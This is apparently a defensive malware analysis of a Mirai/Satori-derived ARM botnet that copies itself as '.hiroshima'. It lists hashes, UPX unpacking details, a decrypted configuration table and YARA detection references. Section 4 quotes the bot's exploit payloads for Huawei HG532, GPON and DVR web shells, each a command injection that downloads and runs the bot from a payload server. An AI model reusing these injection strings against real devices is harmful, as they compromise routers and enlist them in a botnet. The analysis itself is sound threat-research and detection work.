# 31 — Mirai/Satori ARM with UPX LZMA and `.hiroshima` spreading (`31.56.52[.]66`)

Captured on 2026-12-14 19:21 UTC from `31.56.52[.]66:80` via Telnet (login `root`), path `hxxp://31[.]56[.]52[.]66/596a96cc7bf9108cd896f33c44aedc8a/db0fa4b8db0333367e9bda3ab68b8042.<arch>`. Static analysis only; the binaries were unpacked without being executed.

## 1. Summary

| | |
|---|---|
| Family | Mirai/Satori-derived botnet, with exploit-based self-spreading (`huawei.selfrep`, `.hiroshima` process). Attribution to a specific variant is not verified |
| Platform | 32-bit ARM ELF, static; two builds: `.arm` (older-generation EABI) and `.arm7` |
| Packing | UPX 3.95, LZMA method, with ELF header `EI_OSABI` 0x61 in `.arm` (value used by UPX stubs for ARM) |
| Payload server | `31.56.52[.]66:80` |
| Embedded exploits | Huawei UPnP (`/ctrlt/DeviceUpgrade_1`), GPON (`/GponForm/diag_Form?style/`), `jaws` shell (`/shell?cd+/tmp;…`) |

## 2. Samples

| File | SHA-256 | Size |
|---|---|---|
| `5f5e892d8f8da61f_telnet_db0fa4b8db0333367e9bda3ab68b8042.arm` | `5f5e892d8f8da61fd0c0b519275e63e65a2fa304c1d730b0988dfcd1cb9d560d` | 50324 B |
| `7e20938d263354d4_telnet_db0fa4b8db0333367e9bda3ab68b8042.arm7` | `7e20938d263354d4d638d3be795edecd292abd9e38637e7d3a468bc0c20ac4ab` | 75812 B |

Derived files (local archive only, not published):

| File | SHA-256 | Size |
|---|---|---|
| `db0fa4_arm_spacchettato.elf` | `c02f2c9383d9e15b99fed1195bd0d78314c9796fe148e8ea011d56f2025c4d89` | 116792 B |
| `db0fa4_arm7_spacchettato.elf` | `ffe82b26fa3c7e0ed280b0bcf68c5d7fb138658a630d59c7a4340d428a71248c` | 135588 B |

The name `db0fa4b8db0333367e9bda3ab68b8042` is part of the server path and identifies the batch; it is not the file hash.

## 3. How to unpack

`upx -d` is not available here; the script `script/upx_unpack.py` reads `l_info`/`p_info`/`b_info` (each block is a raw LZMA stream with properties `lc=3 lp=0 pb=2`, after a 2-byte header) and reverses the ARM filter `0x50` (`BL` calls are stored in absolute form). Result: valid ARM ELFs of 116792 and 135588 bytes.

## 4. What it does (from the strings of the unpacked binary)

- **Spreading:** HTTP requests to vulnerable devices:
  - `POST /ctrlt/DeviceUpgrade_1` with a UPnP SOAP envelope whose `NewStatusURL` field runs `busybox wget -g 31.56.52[.]66 -l /tmp/.hiroshima -r /596a96cc…/db0fa4b8….mips; chmod 777 * /tmp/.hiroshima; /tmp/.hiroshima huawei.selfrep` (Huawei HG532 router exploit family, CVE-2017-17215);
  - `POST /GponForm/diag_Form?style/` with `x+wget+http://31.56.52[.]66/` (GPON, CVE-2018-10561);
  - `GET /shell?cd+/tmp;rm+-r~*;wget+31.56.52[.]66/jaws;sh+/tmp/jaws` (exploit for DVRs with a web shell, downloads the `jaws` script);
  - `POST /cdn-cgi/` (purpose not determined).
  The requests carry `User-Agent: Hello, World` or `Hello, world`.
- **Name and relaunch argument:** the bot copies itself to `/tmp/.hiroshima` and starts with the argument `huawei.selfrep`.
- **System:** reads `/proc/<pid>/{cmdline,comm,environ,exe,maps,stat,status,fd,task/<tid>/children}` and `/proc/net/{tcp,tcp6,udp,udp6,raw,raw6,packet}`, checks `/etc/ld.so.preload`, explores `/usr/bin`, `/usr/sbin`, `/usr/lib`, `/opt`, `/run`, `/dev/shm`, `/var/tmp`. Typical of killers of competing processes and anti-analysis checks.
- The `.arm7` also reads `/proc/cpuinfo`, `/proc/stat` and `/sys/devices/system/cpu`.

## 5. Detection

- YARA: [`yara/angel_hiroshima_redis.yar`](../../../../yara/angel_hiroshima_redis.yar), rule `Hiroshima_Mirai_Unpacked` (on the unpacked files) and `Hiroshima_UPX_Packed_ARM` (on the packed file, based on the UPX header with anomalous `EI_OSABI` and size).
- Network: HTTP `GET`/`POST` with the requests listed above; payload from `31.56.52[.]66` with path `/596a96cc7bf9108cd896f33c44aedc8a/`.

## 6. Limitations

The role of `bot[.]nulling[.]io` (section 7) is inferred from its position in the table and is **not verified**. The list of target devices is inferred from the requests, not verified on real hardware.

## 7. Decrypted configuration (update 2026-12-21)

The table of the two unpacked files is encrypted with a 1-byte XOR, key `0x04`. The content is the same in both builds:

| `.arm` offset | `.arm7` offset | Decrypted string |
|---|---|---|
| `0x1a7ac` | `0x1efec` | `bot[.]nulling[.]io` |
| `0x1a820` | `0x1f060` | `qtxbot` |
| `0x1a86c` | `0x1f0ac` | `hakai` |
| `0x1a89c` | `0x1f0dc` | `/bin/busybox UNSTABLE` |
| `0x1a8b4` | `0x1f0f4` | `UNSTABLE: applet not found` |
| `0x1a9b4` | `0x1f1f4` | `TSource Engine Query` |

`bot[.]nulling[.]io` is the first entry, where Mirai usually keeps the C2 domain. The `UNSTABLE` and `qtxbot` strings also appear in the table of sample `b17f3e2d85ea2fbc` in [35](../35_Mirai_Rhex_and_Gpon_Jaws/), with the same key: a hint of shared code, not proof of the same operator.

## Decompilation

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), then `clean_c.py`: removed Ghidra's WARNING comments and, where indicated, library functions.

| File in `decompiled/` | Size | Contents |
|---|---:|---|
| `hiroshima_arm7_unpacked.c` | 671 KB | full Ghidra export |
| `hiroshima_arm7_unpacked.function_index.tsv` | 9 KB | address, lines, name |
| `hiroshima_arm7_unpacked.main_functions.c` | 248 KB | selection of main functions |
| `hiroshima_arm_unpacked.c` | 536 KB | full Ghidra export |
| `hiroshima_arm_unpacked.function_index.tsv` | 7 KB | address, lines, name |

The two Mirai samples were packed with UPX: they were unpacked (the derived files are not published: binaries) and then decompiled.
